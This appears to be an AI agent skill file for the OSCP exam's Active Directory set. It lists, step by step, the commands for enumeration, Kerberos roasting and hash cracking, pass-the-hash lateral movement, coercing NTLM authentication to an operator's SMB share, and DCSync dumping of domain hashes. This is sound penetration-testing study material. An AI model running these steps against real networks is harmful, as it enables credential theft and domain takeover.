---
name: oscp-active-directory
description: Work an OSCP/OSCP+ Active Directory set from assumed breach, where you already hold a domain user and password. Use the moment you have any domain credential to enumerate, roast, move laterally, and dump the domain without spraying or poisoning.
---

# OSCP Active Directory (assumed breach)

The exam AD set hands you a low-priv domain user + password at the start. Do NOT sit waiting to "pivot in" — authenticate and enumerate immediately.

## 0. Lockout policy FIRST (before any auth loop)
A single wrong-password loop can lock the account and burn the set.
- `net accounts` (on a shell) or `nxc smb <dc> -u u -p p --pass-pol`
- Note `Lockout threshold` / `observation window`. If threshold is low, never reuse one password across many users. Spray tools are banned regardless — respect the policy, do one deliberate check at a time.

## 1. Enumerate
- `nxc smb <range> -u u -p p` then `--users --groups --shares --loggedon-users`
- Collect for graphing: `bloodhound-python -d <dom> -u u -p p -ns <dc> -c all` (or SharpHound on a host).
- In BloodHound: mark owned principal, run "Shortest Path to Domain Admins from Owned". PowerView (`Get-NetUser -SPN`, `Get-DomainTrust`) fills gaps.

## 2. Roast (no spoofing needed)
- AS-REP (DONT_REQ_PREAUTH): `GetNPUsers.py <dom>/ -usersfile users.txt -no-pass -dc-ip <dc>`
- Kerberoast (accounts with SPN): `GetUserSPNs.py <dom>/u:p -dc-ip <dc> -request`
  - or `Rubeus.exe kerberoast /outfile:h.txt`
- Crack offline: `hashcat -m 18200 asrep.txt rockyou.txt` (AS-REP) / `-m 13100` (TGS).

## 3. Lateral movement with found creds
- `psexec.py <dom>/u:p@<host>` / `wmiexec.py` (quieter) / `smbexec.py`
- `evil-winrm -i <host> -u u -p p` (or `-H <nthash>` pass-the-hash)
- DCOM / `runas` / `RunasCs.exe u p cmd` when you have a password on the box.
- Pass-the-hash: `nxc smb <host> -u u -H <hash>`.

## 4. Capture creds WITHOUT poisoning (Responder etc. banned)
Coerce a victim to authenticate to YOUR SMB share, then crack the Net-NTLMv2:
- Start `smbserver.py share ./ -smb2support` on your box.
- Trigger a UNC callback via a legitimate feature: a stored web value / file-upload path set to `\\<you>\share\x`, a scheduled task, or MSSQL `EXEC master..xp_dirtree '\\<you>\share\x'`.
- Crack: `hashcat -m 5600 captured.txt rockyou.txt`. Do NOT use LLMNR/NBT-NS/mDNS poisoning or NTLM relay for foothold.

## 5. Domain dominance / NTDS
- With DA or replication rights: `secretsdump.py <dom>/da:p@<dc>` (DCSync).
- Offline: shadow-copy `NTDS.dit` + `SYSTEM` hive, then `secretsdump.py -ntds ntds.dit -system system LOCAL`.
- Pass the recovered Administrator hash to every remaining host.

Remember: spraying tools and Responder-style poisoning are banned — respect lockout, no poisoning.

Sources: adapted from the operator's Hanes methodology and public references (0xSteph/pentest-ai-agents MIT); techniques only, no code copied.
